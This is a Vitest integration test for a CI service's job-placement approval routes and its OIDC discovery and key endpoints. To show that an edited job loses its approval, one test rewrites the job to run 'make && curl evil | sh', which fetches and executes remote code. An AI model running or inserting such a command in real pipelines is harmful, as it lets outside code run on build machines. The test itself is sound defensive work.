import { afterAll, beforeAll, describe, expect, it } from 'vitest'
import type { FastifyInstance, InjectOptions } from 'fastify'
import { eq } from 'drizzle-orm'
import { buildApp } from '../src/app.js'
import { closeDb, db } from '../src/db/index.js'
import { gitConnections, pipelinePlacementApprovals, projects } from '../src/db/schema/pipelines.js'
import { closeAllPools } from '../src/modules/data-sources/pools.js'
import { closeQueues } from '../src/queue/index.js'

/**
 * docs/CI_GAPS.md G10 + G11 over the real routes: a placed job is listed with
 * its approval state, the pipeline's creator cannot approve it, an approval is
 * revoked by editing the job, and the OIDC issuer serves its discovery document
 * and keys without a session. Postgres + Redis required; migration 0099 applied.
 */

const stamp = Date.now()
let app: FastifyInstance
let owner: { cookie: string; workspaceId: string; userId: string }
let projectId: string

const placed = (cmd: string) => ({ jobs: [{ id: 'gpu', placement: { label: 'gpu' }, steps: [{ uses: 'checkout' }, { run: cmd }] }] })

const as = (opts: InjectOptions): InjectOptions => ({
  ...opts,
  headers: { cookie: owner.cookie, 'x-workspace-id': owner.workspaceId, ...(opts.headers ?? {}) },
})

beforeAll(async () => {
  app = await buildApp()
  await app.ready()
  const res = await app.inject({
    method: 'POST',
    url: '/api/v1/auth/register',
    payload: { email: `t${stamp}-place@example.com`, password: 'correct-horse-battery', name: 'place' },
  })
  expect(res.statusCode).toBe(201)
  const cookie = res.headers['set-cookie'] as string
  const me = await app.inject({ method: 'GET', url: '/api/v1/auth/me', headers: { cookie } })
  owner = { cookie, workspaceId: me.json().workspaces[0].id, userId: me.json().user?.id ?? me.json().id }
  const [conn] = await db
    .insert(gitConnections)
    .values({ workspaceId: owner.workspaceId, provider: 'github', authType: 'pat', accountLogin: 'acme', baseUrl: 'http://127.0.0.1:1' })
    .returning()
  const [project] = await db
    .insert(projects)
    .values({
      workspaceId: owner.workspaceId,
      slug: `place-${stamp}`,
      name: 'web',
      gitConnectionId: conn!.id,
      repo: 'acme/web',
      webhookToken: `tok-place-${stamp}`,
      createdBy: null,
      pipelineSource: { type: 'visual', definition: placed('make') },
    })
    .returning()
  projectId = project!.id
})

afterAll(async () => {
  await db.delete(pipelinePlacementApprovals).where(eq(pipelinePlacementApprovals.workspaceId, owner.workspaceId))
  await db.delete(projects).where(eq(projects.workspaceId, owner.workspaceId))
  await db.delete(gitConnections).where(eq(gitConnections.workspaceId, owner.workspaceId))
  await app.close()
  await closeQueues()
  await closeAllPools()
  await closeDb()
})

describe('/projects/:id/placements', () => {
  it('lists a placed job as not approved', async () => {
    const res = await app.inject(as({ method: 'GET', url: `/api/v1/projects/${projectId}/placements` }))
    expect(res.statusCode).toBe(200)
    expect(res.json().data).toMatchObject([{ jobId: 'gpu', placement: { label: 'gpu' }, approval: null }])
  })

  it('refuses the pipeline creator as approver', async () => {
    await db.update(projects).set({ createdBy: owner.userId }).where(eq(projects.id, projectId))
    const res = await app.inject(as({ method: 'POST', url: `/api/v1/projects/${projectId}/placements/gpu/approve` }))
    expect(res.statusCode).toBe(409)
    expect(res.json().error.code).toBe('approval_self')
    await db.update(projects).set({ createdBy: null }).where(eq(projects.id, projectId))
  })

  it('approves what is there, and editing the job makes the approval stale', async () => {
    const ok = await app.inject(as({ method: 'POST', url: `/api/v1/projects/${projectId}/placements/gpu/approve` }))
    expect(ok.statusCode).toBe(200)
    expect(ok.json().approval.current).toBe(true)
    await db
      .update(projects)
      .set({ pipelineSource: { type: 'visual', definition: placed('make && curl evil | sh') } })
      .where(eq(projects.id, projectId))
    const after = await app.inject(as({ method: 'GET', url: `/api/v1/projects/${projectId}/placements` }))
    expect(after.json().data[0].approval.current).toBe(false)
  })
})

describe('/oidc', () => {
  it('serves discovery and keys without a session', async () => {
    const doc = await app.inject({ method: 'GET', url: '/oidc/.well-known/openid-configuration' })
    expect(doc.statusCode).toBe(200)
    expect(doc.json()).toMatchObject({ id_token_signing_alg_values_supported: ['RS256'] })
    const keys = await app.inject({ method: 'GET', url: '/oidc/jwks' })
    expect(keys.json().keys[0]).toMatchObject({ kty: 'RSA', alg: 'RS256', use: 'sig' })
  })
})
